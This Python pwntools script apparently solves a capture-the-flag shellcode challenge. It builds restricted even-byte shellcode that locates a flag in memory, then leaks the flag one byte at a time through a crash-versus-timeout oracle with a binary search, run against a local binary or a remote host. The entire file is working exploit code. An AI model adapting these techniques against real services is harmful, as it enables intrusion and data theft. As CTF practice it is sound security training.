#!/usr/bin/env python3
# python3 solve.py              run against the local binary (needs ./prob and ./flag)
# python3 solve.py HOST PORT    run against a remote service
from pwn import *
import sys

BIN = "./prob"

MAX_FLAG_LEN = 0x50
TRIES = 3  # ask every question three times and take the majority


def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    # "Alarm clock" and "Segmentation fault" are printed by the shell that started the program.
    # "exit" keeps bash alive to print them, LC_ALL=C keeps them in English.
    return process(["bash", "-c", f"ulimit -c 0; {BIN}; exit"], env={"LC_ALL": "C"})


def classify(sc: bytes) -> bool:
    votes = []
    for _ in range(TRIES):
        with context.quiet:
            io = conn()
            io.recvuntil(b"Enter your shellcode: ")
            io.send(sc)
            out = io.recvall(timeout=2)
            io.close()

        if b"Alarm clock" in out:
            votes.append(True)
        elif b"Segmentation fault" in out:
            votes.append(False)
        else:
            raise RuntimeError(f"unexpected output: {out!r}")

    return votes.count(True) > votes.count(False)


def flag_byte_prefix(idx: int) -> bytes:
    if idx < 0 or idx >= MAX_FLAG_LEN:
        raise ValueError("idx out of range")

    # flag_mem - return address = 0x4080 - 0x15c6 = 0x2aba, added one byte at a time
    sc = bytearray()
    sc += b"\x58"                  # pop rax ; return address from call shellcode
    sc += b"\x04\xba"              # add al, 0xba
    sc += b"\x80\xd4\x2a"          # adc ah, 0x2a
    sc += b"\x50"                  # push rax
    sc += b"\x80\x54\x24\x02\x00"  # adc byte ptr [rsp+2], 0
    sc += b"\x5e"                  # pop rsi ; rsi = flag_mem
    sc += b"\xac" * (idx + 1)      # lodsb ; al = flag[idx]
    return bytes(sc)


def build_cmp_oracle(idx: int, even_guess: int) -> bytes:
    if even_guess & 1:
        raise ValueError("even_guess must be even")

    sc = bytearray(flag_byte_prefix(idx))
    sc += bytes(
        [
            0xB4, even_guess,  # mov ah, guess
            0x38, 0xE0,        # cmp al, ah
            0x72, 0x04,        # jb crash
            0x38, 0xC0,        # cmp al, al
            0x74, 0xFE,        # jz self ; loop until SIGALRM
            0xF4,              # crash: hlt ; SIGSEGV
        ]
    )
    return bytes(sc)


def build_lsb_oracle(idx: int) -> bytes:
    sc = bytearray(flag_byte_prefix(idx))
    sc += bytes(
        [
            0xD0, 0xE8,  # shr al, 1 ; CF = original bit 0
            0x72, 0x02,  # jb loop
            0x90,        # nop
            0xF4,        # hlt ; bit 0 = 0, SIGSEGV
            0x38, 0xC0,  # loop: cmp al, al
            0x74, 0xFE,  # jz self ; bit 0 = 1, loop until SIGALRM
        ]
    )
    return bytes(sc)


def oracle_ge_even(idx: int, even_guess: int) -> bool:
    sc = build_cmp_oracle(idx, even_guess)
    assert not any(b & 1 for b in sc), sc.hex()
    return classify(sc)


def oracle_lsb(idx: int) -> int:
    sc = build_lsb_oracle(idx)
    assert not any(b & 1 for b in sc), sc.hex()
    return int(classify(sc))


def leak_byte(idx: int) -> int:
    lo, hi = 0, 127
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if oracle_ge_even(idx, mid * 2):
            lo = mid
        else:
            hi = mid - 1

    return lo * 2 | oracle_lsb(idx)


def main():
    leaked = bytearray()

    for idx in range(MAX_FLAG_LEN):
        b = leak_byte(idx)
        leaked.append(b)
        log.success(f"{idx:02d}: 0x{b:02x} {chr(b)!r} -> {leaked.decode('latin-1')!r}")

        if b == 0:
            break
        if b == ord("}") and b"{" in leaked:
            break

    print(bytes(leaked))


if __name__ == "__main__":
    main()
